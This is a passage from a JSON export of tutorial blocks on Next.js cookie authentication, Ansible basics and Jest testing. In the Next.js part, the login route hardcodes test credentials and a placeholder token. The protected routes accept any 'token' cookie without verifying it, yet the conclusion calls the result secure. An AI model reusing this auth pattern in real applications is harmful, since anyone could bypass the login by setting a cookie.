    "before_description": "Ansible is an IT automation tool that helps you manage servers, deploy applications, and perform system configurations. \nIt uses simple YAML files to define tasks and workflows, and it works by connecting to remote machines over SSH (or WinRM for Windows) without requiring agents to be installed on the remote hosts.\nKey Features of Ansible:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-12T14:29:03.829Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:37:30.688Z"
    }
  },
  {
    "_id": {
      "$oid": "6734ec96139f2bcda65ea372"
    },
    "type": "text",
    "asc_index": 0,
    "title": "1. Understanding the Basics of Authentication in Next.js",
    "value": "<ul><li>Verifying user credentials (e.g., email and password).</li>\n<li>Storing an authentication token (e.g., JWT) in the user's browser (often in cookies or localStorage).</li>\n<li>Protecting specific pages and API routes so that only authorized users can access them.</li></ul>",
    "before_description": "Next.js is a powerful framework for React, and it has excellent support for both server-side and client-side rendering. When building a web app that requires authentication, the general flow usually involves:",
    "after_description": null,
    "createdAt": {
      "$date": "2024-11-13T18:14:46.639Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:20:37.435Z"
    }
  },
  {
    "_id": {
      "$oid": "6734ecce139f2bcda65ea373"
    },
    "type": "text",
    "asc_index": 1,
    "title": "2. Setting Up Authorization with Cookies in Next.js",
    "value": "We'll use cookies to store the user's authentication token. This allows the user to stay logged in across different sessions, and the token can be sent with requests to protect routes.",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:15:42.707Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:15:42.707Z"
    }
  },
  {
    "_id": {
      "$oid": "6734ece3139f2bcda65ea374"
    },
    "type": "code",
    "asc_index": 2,
    "title": "2.1. Setting up API to Handle Login",
    "value": "// pages/api/login.js\nimport { setCookie } from 'cookies-next';  // Helper to handle cookies\n\nexport default async function login(req, res) {\n  const { email, password } = req.body;\n  \n  // Check credentials (You should use your own validation here)\n  if (email === 'test@example.com' && password === 'password123') {\n    const token = 'your-jwt-token';  // In a real application, generate JWT token\n    \n    // Set cookie with token\n    setCookie('token', token, { req, res, maxAge: 60 * 60 * 24 * 7 });  // Cookie expires in 7 days\n    return res.status(200).json({ message: 'Login successful' });\n  }\n\n  return res.status(401).json({ message: 'Invalid credentials' });\n}",
    "before_description": "Let’s assume you have an authentication API that validates the user and returns a token (e.g., JWT). We'll store this token in a cookie.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:16:03.452Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:16:03.452Z"
    }
  },
  {
    "_id": {
      "$oid": "6734ecf3139f2bcda65ea375"
    },
    "type": "code",
    "asc_index": 3,
    "title": "2.2. Making API Requests with Authorization Token",
    "value": "// Utility function to fetch data with token\nconst fetchDataWithAuth = async (url, token) => {\n  const response = await fetch(url, {\n    method: 'GET',\n    headers: {\n      'Authorization': `Bearer ${token}`,\n    },\n  });\n  return await response.json();\n};",
    "before_description": "Now, you can use this token in your API requests. For example, to fetch data from a protected route, you would include the token in the request headers.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:16:19.203Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:16:19.203Z"
    }
  },
  {
    "_id": {
      "$oid": "6734ed00139f2bcda65ea376"
    },
    "type": "text",
    "asc_index": 4,
    "title": "3. Protecting Server-Side Routes with getServerSideProps",
    "value": "In Next.js, getServerSideProps runs on the server every time a page is requested. You can use this to check for the authentication token before rendering the page.",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:16:32.934Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:16:32.934Z"
    }
  },
  {
    "_id": {
      "$oid": "6734ed10139f2bcda65ea377"
    },
    "type": "code",
    "asc_index": 5,
    "title": "3.1. Redirect Unauthorized Users",
    "value": "// pages/protected-page.js\nimport { parseCookies } from 'nookies'; // Package to handle cookies in Next.js\n\nexport async function getServerSideProps(context) {\n  const cookies = parseCookies(context);\n  const token = cookies.token;\n\n  // If token doesn't exist, redirect to login page\n  if (!token) {\n    return {\n      redirect: {\n        destination: '/login',  // Redirect to login if no token\n        permanent: false,  // Temporary redirect\n      },\n    };\n  }\n\n  // Proceed to fetch protected data\n  const data = await fetchDataWithAuth('https://api.example.com/protected', token);\n\n  return {\n    props: { data },\n  };\n}\n\nexport default function ProtectedPage({ data }) {\n  return (\n    <div>\n      <h1>Protected Content</h1>\n      <p>Data: {JSON.stringify(data)}</p>\n    </div>\n  );\n}",
    "before_description": "If the user is not authenticated, you can redirect them to the login page.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:16:48.039Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:16:48.039Z"
    }
  },
  {
    "_id": {
      "$oid": "6734ed21139f2bcda65ea378"
    },
    "type": "text",
    "asc_index": 6,
    "title": "4. Handling Authorization on the Client Side",
    "value": "On the client-side, you may want to check whether the user is logged in before rendering specific components or pages. \nWe’ll use the useEffect hook to check for the authentication token and perform a redirect if necessary.",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:17:05.432Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:17:05.432Z"
    }
  },
  {
    "_id": {
      "$oid": "6734ed34139f2bcda65ea379"
    },
    "type": "code",
    "asc_index": 7,
    "title": "4.1. Redirecting Unauthenticated Users in Components",
    "value": "// components/ProtectedComponent.js\nimport { useEffect } from 'react';\nimport { useRouter } from 'next/router';\nimport { parseCookies } from 'nookies';  // To parse cookies client-side\n\nconst ProtectedComponent = () => {\n  const router = useRouter();\n  const cookies = parseCookies();\n  const token = cookies.token;\n\n  useEffect(() => {\n    if (!token) {\n      // If no token, redirect to login\n      router.push('/login');\n    }\n  }, [token]);\n\n  return (\n    <div>\n      <h2>This is a protected component.</h2>\n      <p>If you are seeing this, you're logged in.</p>\n    </div>\n  );\n};\n\nexport default ProtectedComponent;",
    "before_description": "You can use the useRouter hook from Next.js to redirect unauthenticated users from the client side.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:17:24.185Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:17:24.185Z"
    }
  },
  {
    "_id": {
      "$oid": "6734ed41139f2bcda65ea37a"
    },
    "type": "code",
    "asc_index": 8,
    "title": "5. Creating the Login Page",
    "value": "// pages/login.js\nimport { useState } from 'react';\nimport { useRouter } from 'next/router';\n\nexport default function LoginPage() {\n  const [email, setEmail] = useState('');\n  const [password, setPassword] = useState('');\n  const router = useRouter();\n\n  const handleLogin = async (e) => {\n    e.preventDefault();\n\n    const response = await fetch('/api/login', {\n      method: 'POST',\n      body: JSON.stringify({ email, password }),\n      headers: { 'Content-Type': 'application/json' },\n    });\n\n    const data = await response.json();\n\n    if (response.status === 200) {\n      router.push('/protected-page');  // Redirect to protected page after successful login\n    } else {\n      alert(data.message);  // Show error if login fails\n    }\n  };\n\n  return (\n    <div>\n      <h1>Login</h1>\n      <form onSubmit={handleLogin}>\n        <div>\n          <label>Email</label>\n          <input\n            type=\"email\"\n            value={email}\n            onChange={(e) => setEmail(e.target.value)}\n            required\n          />\n        </div>\n        <div>\n          <label>Password</label>\n          <input\n            type=\"password\"\n            value={password}\n            onChange={(e) => setPassword(e.target.value)}\n            required\n          />\n        </div>\n        <button type=\"submit\">Login</button>\n      </form>\n    </div>\n  );\n}",
    "before_description": "Now let's create the login page where users will provide their credentials to log in.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:17:37.166Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:17:37.166Z"
    }
  },
  {
    "_id": {
      "$oid": "6734ed59139f2bcda65ea37b"
    },
    "type": "code",
    "asc_index": 9,
    "title": "6. Logging Out",
    "value": "// pages/api/logout.js\nimport { deleteCookie } from 'cookies-next';\n\nexport default function logout(req, res) {\n  deleteCookie('token', { req, res });\n  return res.status(200).json({ message: 'Logged out successfully' });\n}\n",
    "before_description": "To log out a user, you simply need to delete the authentication token from the cookies and redirect them to the login page or home page.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:18:01.485Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:18:01.485Z"
    }
  },
  {
    "_id": {
      "$oid": "6734ed67139f2bcda65ea37c"
    },
    "type": "code",
    "asc_index": 10,
    "title": "",
    "value": "// In your component, add logout functionality\nconst handleLogout = async () => {\n  await fetch('/api/logout');\n  window.location.href = '/login';  // Redirect to login after logout\n};\n",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:18:15.918Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:18:15.918Z"
    }
  },
  {
    "_id": {
      "$oid": "6734ed78139f2bcda65ea37d"
    },
    "type": "code",
    "asc_index": 11,
    "title": "7. Protecting API Routes",
    "value": "// pages/api/protected-api.js\nimport { parseCookies } from 'nookies';\n\nexport default async function handler(req, res) {\n  const cookies = parseCookies({ req });\n  const token = cookies.token;\n\n  if (!token) {\n    return res.status(401).json({ message: 'Unauthorized' });\n  }\n\n  // Your protected API logic here...\n  res.status(200).json({ message: 'This is protected data' });\n}",
    "before_description": "To protect an API route, you need to verify the authentication token sent with the request. Here's how you can protect API routes in Next.js:\n\n",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:18:32.398Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:18:32.398Z"
    }
  },
  {
    "_id": {
      "$oid": "6734edac139f2bcda65ea37e"
    },
    "type": "text",
    "asc_index": 12,
    "title": "8. Conclusion",
    "value": "    <ul><li>Learned how to set up authentication using cookies in Next.js.</li>\n    <li>Protected routes and APIs with server-side checks using getServerSideProps.</li>\n    <li>Implemented client-side checks with useEffect and useRouter.</li>\n    <li>Created a simple login page and logout functionality.</li></ul>\n\n",
    "before_description": "In this tutorial, we have:",
    "after_description": "Now, you can ensure that only authenticated users can access certain pages and APIs, providing a secure and seamless user experience for your Next.js app.",
    "createdAt": {
      "$date": "2024-11-13T18:19:24.755Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:19:24.755Z"
    }
  },
  {
    "_id": {
      "$oid": "6734f202139f2bcda65ea37f"
    },
    "type": "text",
    "asc_index": 1,
    "title": "2. Ansible Installation",
    "value": "Before you can start using Ansible, you need to install it on your local machine (control machine). \nAnsible is typically installed on Linux or macOS systems, and it can be installed via pip (Python package manager) or using the package manager for your distribution.",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:37:54.354Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:37:54.354Z"
    }
  },
  {
    "_id": {
      "$oid": "6734f222139f2bcda65ea380"
    },
    "type": "command",
    "asc_index": 2,
    "title": "Installing Ansible with Pip",
    "value": "pip install ansible",
    "before_description": "Install Python (if not already installed).\n\nUse pip to install Ansible:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:38:26.388Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:38:26.388Z"
    }
  },
  {
    "_id": {
      "$oid": "6734f230139f2bcda65ea381"
    },
    "type": "command",
    "asc_index": 3,
    "title": "Installing Ansible on Ubuntu (Linux)",
    "value": "sudo apt update\nsudo apt install ansible",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:38:40.988Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:38:40.988Z"
    }
  },
  {
    "_id": {
      "$oid": "6734f23f139f2bcda65ea382"
    },
    "type": "command",
    "asc_index": 4,
    "title": "Verify Installation",
    "value": "ansible --version",
    "before_description": "After installation, verify it by checking the version of Ansible:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:38:55.858Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:38:55.858Z"
    }
  },
  {
    "_id": {
      "$oid": "6734f24a139f2bcda65ea383"
    },
    "type": "text",
    "asc_index": 5,
    "title": "3. Ansible Basics",
    "value": "Ansible works by interacting with inventory (hosts or machines) and using playbooks to define automation tasks.\n",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:39:06.919Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:39:06.919Z"
    }
  },
  {
    "_id": {
      "$oid": "6734f266139f2bcda65ea384"
    },
    "type": "code",
    "asc_index": 6,
    "title": "Ansible Inventory",
    "value": "[webservers]\nweb1.example.com\nweb2.example.com\n\n[dbservers]\ndb1.example.com\ndb2.example.com",
    "before_description": "The inventory is a list of all the machines you want to manage. It can be a simple file or an external source like a cloud provider.\n\nYou can define the inventory in a simple text file, typically located at /etc/ansible/hosts.\n\nExample of an Inventory File:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:39:34.905Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:39:34.905Z"
    }
  },
  {
    "_id": {
      "$oid": "6734f278139f2bcda65ea385"
    },
    "type": "command",
    "asc_index": 7,
    "title": "",
    "value": "ansible -i inventory_file all -m ping",
    "before_description": "Alternatively, you can specify the inventory file using the -i flag:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:39:52.017Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:39:52.017Z"
    }
  },
  {
    "_id": {
      "$oid": "6734f28b139f2bcda65ea386"
    },
    "type": "code",
    "asc_index": 8,
    "title": "Ansible Playbooks",
    "value": "---\n- name: Install Nginx on webservers\n  hosts: webservers\n  become: yes\n\n  tasks:\n    - name: Install Nginx\n      apt:\n        name: nginx\n        state: present",
    "before_description": "Playbooks are YAML files where you define the tasks that need to be executed on the managed machines.\n\nA playbook can have multiple plays, each targeting a group of hosts and a set of tasks.\n\nHere’s an example of a basic playbook that installs Nginx on the web servers:",
    "after_description": "Explanation:\n\n    name: Describes the task in human-readable terms.\n    hosts: Specifies which group of machines (from the inventory) to target.\n    become: Indicates whether to run the task with elevated privileges (e.g., using sudo).\n    tasks: A list of tasks to run.\n\n",
    "createdAt": {
      "$date": "2024-11-13T18:40:11.186Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:40:29.500Z"
    }
  },
  {
    "_id": {
      "$oid": "6734f2a8139f2bcda65ea387"
    },
    "type": "text",
    "asc_index": 9,
    "title": "4. Ansible Commands",
    "value": "You can interact with Ansible through the command line using various commands. Here are a few common ones:",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:40:40.378Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:40:40.378Z"
    }
  },
  {
    "_id": {
      "$oid": "6734f2bb139f2bcda65ea388"
    },
    "type": "command",
    "asc_index": 10,
    "title": "Running a Single Command on Multiple Hosts",
    "value": "ansible all -m ping",
    "before_description": "You can use ansible to run a module on a host or group of hosts.\n\nExample (ping all hosts in the inventory):",
    "after_description": "This will attempt to ping all the hosts in your inventory.",
    "createdAt": {
      "$date": "2024-11-13T18:40:59.103Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:40:59.103Z"
    }
  },
  {
    "_id": {
      "$oid": "6734f2d5139f2bcda65ea389"
    },
    "type": "command",
    "asc_index": 11,
    "title": "Running a Playbook",
    "value": "ansible-playbook install_nginx.yml",
    "before_description": "To run a playbook, use the ansible-playbook command.\n\nExample:",
    "after_description": "This command will run the install_nginx.yml playbook, which installs Nginx on the machines listed in the webservers group.",
    "createdAt": {
      "$date": "2024-11-13T18:41:25.748Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:41:25.748Z"
    }
  },
  {
    "_id": {
      "$oid": "6734f2e1139f2bcda65ea38a"
    },
    "type": "text",
    "asc_index": 12,
    "title": "5. Creating and Running an Ansible Playbook",
    "value": "Let's create a simple playbook to install Apache on a group of web servers.",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:41:37.201Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:41:37.201Z"
    }
  },
  {
    "_id": {
      "$oid": "6734f2ed139f2bcda65ea38b"
    },
    "type": "code",
    "asc_index": 13,
    "title": "Example Playbook: Install Apache",
    "value": "---\n- name: Install Apache Web Server\n  hosts: webservers\n  become: yes\n\n  tasks:\n    - name: Update apt cache\n      apt:\n        update_cache: yes\n\n    - name: Install Apache\n      apt:\n        name: apache2\n        state: present\n\n    - name: Start Apache service\n      service:\n        name: apache2\n        state: started\n        enabled: yes",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:41:49.585Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:41:49.585Z"
    }
  },
  {
    "_id": {
      "$oid": "6734f308139f2bcda65ea38c"
    },
    "type": "command",
    "asc_index": 14,
    "title": "Running the Playbook",
    "value": "ansible-playbook -i inventory_file install_apache.yml",
    "before_description": "Now, you can run the playbook with the following command:",
    "after_description": "This will:\n\n    Update the apt cache.\n    Install the Apache package.\n    Ensure the Apache service is started and enabled on boot.",
    "createdAt": {
      "$date": "2024-11-13T18:42:16.469Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:42:16.469Z"
    }
  },
  {
    "_id": {
      "$oid": "6734f31d139f2bcda65ea38d"
    },
    "type": "code",
    "asc_index": 15,
    "title": "6. Ansible Modules",
    "value": "- name: Copy a file to the webserver\n  hosts: webservers\n  tasks:\n    - name: Copy index.html\n      copy:\n        src: ./index.html\n        dest: /var/www/html/index.html",
    "before_description": "Ansible modules are units of work that Ansible executes. They perform tasks like installing software, copying files, or managing services. Some common modules include:\n\n    apt: For managing packages on Debian-based systems.\n    yum: For managing packages on Red Hat-based systems.\n    service: For managing services (e.g., starting, stopping, enabling).\n    copy: For copying files to remote servers.\n\nExample using the copy module to copy a file to a remote server:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:42:37.757Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:42:37.757Z"
    }
  },
  {
    "_id": {
      "$oid": "6734f329139f2bcda65ea38e"
    },
    "type": "text",
    "asc_index": 16,
    "title": "7. Ansible Roles",
    "value": "Roles are a way to organize your playbooks and make them reusable. Roles can contain tasks, templates, variables, and files needed to configure a specific part of your infrastructure.",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:42:49.734Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:42:49.734Z"
    }
  },
  {
    "_id": {
      "$oid": "6734f33d139f2bcda65ea38f"
    },
    "type": "command",
    "asc_index": 17,
    "title": "Creating a Role",
    "value": "ansible-galaxy init apache",
    "before_description": "To create a role, you can use the ansible-galaxy command:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:43:09.270Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:43:09.270Z"
    }
  },
  {
    "_id": {
      "$oid": "6734f351139f2bcda65ea390"
    },
    "type": "code",
    "asc_index": 18,
    "title": "",
    "value": "apache/\n├── defaults/\n├── files/\n├── handlers/\n├── meta/\n├── tasks/\n│   └── main.yml\n├── templates/\n└── vars/",
    "before_description": "This will generate a directory structure like:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:43:29.433Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:43:29.433Z"
    }
  },
  {
    "_id": {
      "$oid": "6734f35c139f2bcda65ea391"
    },
    "type": "code",
    "asc_index": 19,
    "title": "",
    "value": "---\n- name: Install Apache Web Server\n  hosts: webservers\n  become: yes\n  roles:\n    - apache",
    "before_description": "Now, you can define tasks in the tasks/main.yml file and include the role in your playbook:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:43:40.721Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:43:40.721Z"
    }
  },
  {
    "_id": {
      "$oid": "6734f375139f2bcda65ea392"
    },
    "type": "code",
    "asc_index": 20,
    "title": "8. Best Practices",
    "value": "vars:\n  apache_port: 80\n\ntasks:\n  - name: Ensure Apache is listening on port 80\n    service:\n      name: apache2\n      state: started\n      enabled: yes\n    notify:\n      - restart apache",
    "before_description": "Use Variables: Use variables to make playbooks more flexible and reusable.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:44:05.094Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:44:05.094Z"
    }
  },
  {
    "_id": {
      "$oid": "6734f37c139f2bcda65ea393"
    },
    "type": "text",
    "asc_index": 21,
    "title": "",
    "value": "Use Handlers: Handlers are special tasks that are only triggered when notified (e.g., restart a service after a configuration change).",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:44:12.949Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:44:12.949Z"
    }
  },
  {
    "_id": {
      "$oid": "6734f38a139f2bcda65ea394"
    },
    "type": "command",
    "asc_index": 22,
    "title": "",
    "value": "ansible-playbook install_apache.yml --tags install",
    "before_description": "Use Tags: Tags allow you to run specific parts of your playbook. For example, if you want to run only the \"install\" part of your playbook:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:44:26.656Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:44:26.656Z"
    }
  },
  {
    "_id": {
      "$oid": "6734f391139f2bcda65ea395"
    },
    "type": "text",
    "asc_index": 23,
    "title": "",
    "value": "Group Your Hosts: Group your hosts logically in the inventory file (e.g., webservers, dbservers).",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:44:33.917Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:44:33.917Z"
    }
  },
  {
    "_id": {
      "$oid": "6734f398139f2bcda65ea396"
    },
    "type": "text",
    "asc_index": 24,
    "title": "",
    "value": "Use Ansible Vault: Ansible Vault allows you to encrypt sensitive data (e.g., passwords, API keys) in your playbooks.",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:44:40.341Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:44:40.341Z"
    }
  },
  {
    "_id": {
      "$oid": "6734f3c8139f2bcda65ea397"
    },
    "type": "text",
    "asc_index": 25,
    "title": "9. Conclusion",
    "value": "In this tutorial, we've covered the basics of Ansible, including:\n\n    <ul><li>Installation and setup</li>\n    <li>Ansible inventory and playbooks</li>\n    <li>Running Ansible commands and playbooks</li>\n    <li>Using Ansible modules and roles</li>\n    <li>Best practices for writing maintainable playbooks</li></ul>\n\nAnsible is a powerful tool for automating server management, deployment, and configuration tasks. By learning how to structure your playbooks and use Ansible effectively, you can automate repetitive tasks and make your infrastructure more efficient and scalable.\n\nAs you get more comfortable with Ansible, you can explore advanced topics like Ansible Galaxy (to reuse existing roles), Ansible Tower (for a web UI), and more complex workflows.\n\nHappy automating!",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-13T18:45:28.675Z"
    },
    "updatedAt": {
      "$date": "2024-11-13T18:45:29.746Z"
    }
  },
  {
    "_id": {
      "$oid": "67362e155db4f48783e1c9b1"
    },
    "type": "command",
    "asc_index": 1,
    "title": "",
    "value": "npm install --save-dev jest",
    "before_description": "Step 2: Install Jest\n\nNext, install Jest as a development dependency.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-14T17:06:29.920Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T17:06:29.920Z"
    }
  },
  {
    "_id": {
      "$oid": "67362e345db4f48783e1c9b2"
    },
    "type": "code",
    "asc_index": 2,
    "title": "",
    "value": "\"scripts\": {\n  \"test\": \"jest\"\n}",
    "before_description": "Step 3: Add a Test Script\n\nOpen the package.json file and modify the scripts section to add a test command that runs Jest.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-14T17:07:00.913Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T17:07:00.913Z"
    }
  },
  {
    "_id": {
      "$oid": "67362e4a5db4f48783e1c9b3"
    },
    "type": "code",
    "asc_index": 3,
    "title": "2. Write a Simple Node.js Function",
    "value": "const add = (a, b) => a + b;\nconst subtract = (a, b) => a - b;\nconst multiply = (a, b) => a * b;\nconst divide = (a, b) => b !== 0 ? a / b : 'Cannot divide by zero';\n\nmodule.exports = { add, subtract, multiply, divide };",
    "before_description": "Let's write a simple Node.js function to test. Create a new file called math.js:",
    "after_description": "In this file, we have simple functions to add, subtract, multiply, and divide numbers.",
    "createdAt": {
      "$date": "2024-11-14T17:07:22.586Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T17:07:22.586Z"
    }
  },
  {
    "_id": {
      "$oid": "67362e5f5db4f48783e1c9b4"
    },
    "type": "code",
    "asc_index": 4,
    "title": "3. Create Test File",
    "value": "// math.test.js\nconst { add, subtract, multiply, divide } = require('./math');\n\ntest('adds 1 + 2 to equal 3', () => {\n  expect(add(1, 2)).toBe(3);\n});\n\ntest('subtracts 5 - 3 to equal 2', () => {\n  expect(subtract(5, 3)).toBe(2);\n});\n\ntest('multiplies 3 * 3 to equal 9', () => {\n  expect(multiply(3, 3)).toBe(9);\n});\n\ntest('divides 6 / 2 to equal 3', () => {\n  expect(divide(6, 2)).toBe(3);\n});\n\ntest('divide by zero returns error message', () => {\n  expect(divide(6, 0)).toBe('Cannot divide by zero');\n});",
    "before_description": "Now, we’ll write Jest tests for this math.js file. Create a math.test.js file in the same directory:",
    "after_description": "Here, we have five tests, one for each operation in math.js. We're using Jest's expect() and toBe() functions to assert that the results are correct.",
    "createdAt": {
      "$date": "2024-11-14T17:07:43.690Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T17:07:43.690Z"
    }
  },
  {
    "_id": {
      "$oid": "67362e7e5db4f48783e1c9b5"
    },
    "type": "command",
    "asc_index": 5,
    "title": "4. Run the Tests",
    "value": "npm test",
    "before_description": "Now, you can run the tests using the following command:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-14T17:08:14.369Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T17:08:14.369Z"
    }
  },
  {
    "_id": {
      "$oid": "67362e8f5db4f48783e1c9b6"
    },
    "type": "command",
    "asc_index": 6,
    "title": "",
    "value": "> nodejs-jest-tutorial@1.0.0 test\n> jest\n\nPASS  ./math.test.js\n  ✓ adds 1 + 2 to equal 3 (3 ms)\n  ✓ subtracts 5 - 3 to equal 2\n  ✓ multiplies 3 * 3 to equal 9\n  ✓ divides 6 / 2 to equal 3\n  ✓ divide by zero returns error message\n\nTest Suites: 1 passed, 1 total\nTests:       5 passed, 5 total\n",
    "before_description": "Jest will automatically find all the files with .test.js in the name and run them. You should see output similar to this:",
    "after_description": "If all tests pass, you're ready to start writing more tests for your Node.js project!",
    "createdAt": {
      "$date": "2024-11-14T17:08:31.113Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T17:08:31.113Z"
    }
  },
  {
    "_id": {
      "$oid": "67362eb35db4f48783e1c9b7"
    },
    "type": "code",
    "asc_index": 7,
    "title": "5. Mocking Functions with Jest",
    "value": "// fetchData.js\nconst fetchData = (url) => {\n  return fetch(url)\n    .then(response => response.json())\n    .catch(error => console.error('Error:', error));\n};\n\nmodule.exports = fetchData;\n",
    "before_description": "Jest also provides a powerful mocking functionality. Let's say you want to test a function that calls an external API or interacts with a database. You can mock those functions.\n\nHere's an example of how to mock a function.\nExample: Mocking an HTTP request\n\nLet's say you have a function that fetches data from an API:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-14T17:09:07.652Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T17:09:07.652Z"
    }
  },
  {
    "_id": {
      "$oid": "67362edb5db4f48783e1c9b8"
    },
    "type": "code",
    "asc_index": 8,
    "title": "",
    "value": "// fetchData.test.js\nconst fetchData = require('./fetchData');\n\n// Mocking the global fetch function\nglobal.fetch = jest.fn(() =>\n  Promise.resolve({\n    json: () => Promise.resolve({ data: 'sample data' }),\n  })\n);\n\ntest('fetches data successfully', async () => {\n  const result = await fetchData('https://api.example.com/data');\n  expect(result.data).toBe('sample data');\n  expect(fetch).toHaveBeenCalledWith('https://api.example.com/data');\n});\n",
    "before_description": "You can test this function by mocking the fetch function, like so:\n",
    "after_description": "In this example, fetch is mocked to return a Promise with the data we expect, and the test checks that fetchData correctly handles the data.",
    "createdAt": {
      "$date": "2024-11-14T17:09:47.213Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T17:09:47.213Z"
    }
  },
  {
    "_id": {
      "$oid": "67362eef5db4f48783e1c9b9"
    },
    "type": "code",
    "asc_index": 9,
    "title": "6. Using Jest for Async Tests",
    "value": "// asyncFunction.js\nconst fetchDataAsync = () => {\n  return new Promise((resolve, reject) => {\n    setTimeout(() => resolve('Async data'), 1000);\n  });\n};\n\nmodule.exports = fetchDataAsync;",
    "before_description": "Jest supports async tests using async/await, and it also supports Promises and callback-based tests.\n\nHere's an example of testing a function that returns a promise:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-14T17:10:07.348Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T17:10:07.348Z"
    }
  },
  {
    "_id": {
      "$oid": "67362ef95db4f48783e1c9ba"
    },
    "type": "code",
    "asc_index": 10,
    "title": "",
    "value": "// asyncFunction.test.js\nconst fetchDataAsync = require('./asyncFunction');\n\ntest('fetchDataAsync returns async data', async () => {\n  const data = await fetchDataAsync();\n  expect(data).toBe('Async data');\n});\n",
    "before_description": "Now test it:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-14T17:10:17.268Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T17:10:17.268Z"
    }
  },
  {
    "_id": {
      "$oid": "67362f0b5db4f48783e1c9bb"
    },
    "type": "command",
    "asc_index": 11,
    "title": "7. Coverage Reporting",
    "value": "npm test -- --coverage",
    "before_description": "Jest also has a built-in coverage reporter. You can run tests with coverage to see which lines of your code are being tested and which aren't:",
    "after_description": "This will output a coverage report in the terminal, showing you what percentage of your code is covered by tests.",
    "createdAt": {
      "$date": "2024-11-14T17:10:35.643Z"
    },
    "updatedAt": {
